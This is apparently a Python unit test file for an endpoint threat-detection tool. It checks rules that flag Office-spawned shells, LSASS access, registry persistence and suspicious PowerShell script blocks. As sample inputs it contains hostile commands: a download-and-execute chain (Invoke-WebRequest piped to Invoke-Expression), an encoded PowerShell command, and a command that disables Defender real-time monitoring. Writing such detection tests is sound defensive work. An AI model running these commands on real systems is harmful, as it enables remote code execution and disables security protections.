from __future__ import annotations

import tempfile
import unittest
from pathlib import Path

from ironshield.models import ProcessItem
from ironshield.telemetry import (
    EndpointBaseline,
    OfflineIndicators,
    build_network_connection,
    evaluate_process_relationships,
    timeline_event_from_log_row,
)


class TelemetryTests(unittest.TestCase):
    def test_process_relationship_rules_use_current_snapshot(self) -> None:
        parent = ProcessItem(pid=10, name="WINWORD.EXE", executable_path=None, risk_score=0, risk_level="Clean")
        child = ProcessItem(
            pid=11,
            name="cmd.exe",
            executable_path=None,
            risk_score=0,
            risk_level="Clean",
            parent_pid=10,
            command_line="cmd.exe /c whoami",
        )

        parent.process_created_at = "2026-07-04T00:00:00Z"
        child.process_created_at = "2026-07-04T00:00:01Z"
        findings = evaluate_process_relationships([parent, child])

        codes = {reason.code for finding in findings for reason in finding.reasons}
        self.assertIn("office_shell_child", codes)

    def test_script_engine_network_tool_rule(self) -> None:
        parent = ProcessItem(pid=20, name="wscript.exe", executable_path=None, risk_score=0, risk_level="Clean")
        child = ProcessItem(pid=21, name="certutil.exe", executable_path=None, risk_score=0, risk_level="Clean", parent_pid=20)

        parent.process_created_at = "2026-07-04T00:00:00Z"
        child.process_created_at = "2026-07-04T00:00:01Z"
        findings = evaluate_process_relationships([parent, child])

        codes = {reason.code for finding in findings for reason in finding.reasons}
        self.assertIn("script_engine_network_tool", codes)

    def test_network_connection_uses_offline_indicators_and_baseline(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            baseline = EndpointBaseline(Path(tmp) / "baseline.json")
            indicators = OfflineIndicators(ips={"203.0.113.10"})

            first = build_network_connection(
                protocol="TCP",
                local_address="10.0.0.5",
                local_port=50000,
                remote_address="203.0.113.10",
                remote_port=443,
                state="Established",
                pid=100,
                process_name="sample.exe",
                indicators=indicators,
                baseline=baseline,
            )
            second = build_network_connection(
                protocol="TCP",
                local_address="10.0.0.5",
                local_port=50000,
                remote_address="203.0.113.10",
                remote_port=443,
                state="Established",
                pid=100,
                process_name="sample.exe",
                indicators=indicators,
                baseline=baseline,
            )

            self.assertTrue(first.first_seen)
            self.assertFalse(second.first_seen)
            self.assertIn("offline_ip_indicator", {reason.code for reason in first.reasons})
            self.assertEqual(first.risk_level, "High")

    def test_sysmon_process_create_event_adds_timeline_signal(self) -> None:
        row = {
            "ProviderName": "Microsoft-Windows-Sysmon",
            "Id": 1,
            "TimeCreated": "2026-07-04T12:00:00Z",
            "Message": "Image: C:\\Windows\\System32\\cmd.exe\nParentImage: C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
        }

        event = timeline_event_from_log_row(row)

        self.assertIsNotNone(event)
        assert event is not None
        self.assertEqual(event.category, "process_creation")
        self.assertIn("event_office_shell_child", {reason.code for reason in event.reasons})

    def test_event_rules_cover_lsass_registry_file_and_powershell(self) -> None:
        rows = [
            {
                "ProviderName": "Microsoft-Windows-Sysmon",
                "Id": 10,
                "Message": "Image: C:\\Temp\\tool.exe\nTargetImage: C:\\Windows\\System32\\lsass.exe",
            },
            {
                "ProviderName": "Microsoft-Windows-Sysmon",
                "Id": 13,
                "Message": "TargetObject: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
            },
            {
                "ProviderName": "Microsoft-Windows-Sysmon",
                "Id": 11,
                "Message": "TargetFilename: C:\\Users\\a\\AppData\\Roaming\\bad.dll",
            },
            {
                "ProviderName": "Microsoft-Windows-PowerShell",
                "Id": 4104,
                "Message": "ScriptBlockText: powershell -EncodedCommand Invoke-Expression DownloadString",
            },
        ]

        codes = {
            reason.code
            for row in rows
            for reason in (timeline_event_from_log_row(row) or None).reasons  # type: ignore[union-attr]
        }

        self.assertIn("event_lsass_access", codes)
        self.assertIn("event_registry_persistence", codes)
        self.assertIn("event_appdata_dll_drop", codes)
        self.assertIn("ps4104_base64_network_execution_chain", codes)

    def test_powershell_4104_benign_read_only_event_stays_low(self) -> None:
        event = timeline_event_from_log_row(
            _powershell_row("Get-Process | Select-Object Name,Id", script_block_id="benign-1")
        )

        self.assertIsNotNone(event)
        assert event is not None
        self.assertEqual(event.category, "powershell_script")
        self.assertEqual(event.risk_level, "Low")
        self.assertLess(event.risk_score, 25)
        self.assertIn("ps4104_read_only_admin", {reason.code for reason in event.reasons})
        self.assertEqual(event.metadata["script_block_id"], "benign-1")

    def test_powershell_4104_encoded_command_scores_high(self) -> None:
        event = timeline_event_from_log_row(
            _powershell_row("powershell.exe -EncodedCommand SQBFAFgA", script_block_id="encoded-1")
        )

        self.assertIsNotNone(event)
        assert event is not None
        self.assertEqual(event.risk_level, "High")
        self.assertGreaterEqual(event.risk_score, 60)
        self.assertLess(event.risk_score, 85)
        self.assertIn("ps4104_encoded_command", {reason.code for reason in event.reasons})

    def test_powershell_4104_iwr_iex_chain_scores_high(self) -> None:
        event = timeline_event_from_log_row(
            _powershell_row("Invoke-WebRequest https://example.invalid/a.ps1 | Invoke-Expression", script_block_id="chain-1")
        )

        self.assertIsNotNone(event)
        assert event is not None
        self.assertEqual(event.risk_level, "High")
        self.assertIn("ps4104_download_execute_chain", {reason.code for reason in event.reasons})
        self.assertIn("invoke-webrequest", event.metadata["matched_patterns"])
        self.assertIn("invoke-expression", event.metadata["matched_patterns"])

    def test_powershell_4104_defender_tampering_scores_critical(self) -> None:
        event = timeline_event_from_log_row(
            _powershell_row("Set-MpPreference -DisableRealtimeMonitoring $true", script_block_id="defender-1")
        )

        self.assertIsNotNone(event)
        assert event is not None
        self.assertEqual(event.risk_level, "Critical")
        self.assertGreaterEqual(event.risk_score, 85)
        self.assertIn("ps4104_defender_tampering", {reason.code for reason in event.reasons})

    def test_powershell_4104_missing_script_text_does_not_crash(self) -> None:
        event = timeline_event_from_log_row(
            {
                "ProviderName": "Microsoft-Windows-PowerShell",
                "Id": 4104,
                "TimeCreated": "2026-07-04T12:00:00Z",
                "Message": "ScriptBlock ID: missing-1\nPath:",
            }
        )

        self.assertIsNotNone(event)
        assert event is not None
        self.assertEqual(event.risk_level, "Clean")
        self.assertTrue(event.metadata["script_block_text_missing"])

    def test_powershell_4104_malformed_xml_preserves_parse_error(self) -> None:
        event = timeline_event_from_log_row(
            {
                "ProviderName": "Microsoft-Windows-PowerShell",
                "Id": 4104,
                "TimeCreated": "2026-07-04T12:00:00Z",
                "Xml": "<Event><System>",
            }
        )

        self.assertIsNotNone(event)
        assert event is not None
        self.assertEqual(event.risk_level, "Clean")
        self.assertIn("xml_parse_error", event.metadata)
        self.assertTrue(event.metadata["script_block_text_missing"])


def _powershell_row(script_text: str, script_block_id: str = "sb-1") -> dict[str, object]:
    return {
        "ProviderName": "Microsoft-Windows-PowerShell",
        "Id": 4104,
        "TimeCreated": "2026-07-04T12:00:00Z",
        "RecordId": 99,
        "MachineName": "LAB1",
        "User": "LAB\\analyst",
        "ProcessId": 4242,
        "Message": (
            f"Creating Scriptblock text (1 of 1):\n{script_text}\n\n"
            f"ScriptBlock ID: {script_block_id}\nPath:"
        ),
    }


if __name__ == "__main__":
    unittest.main()
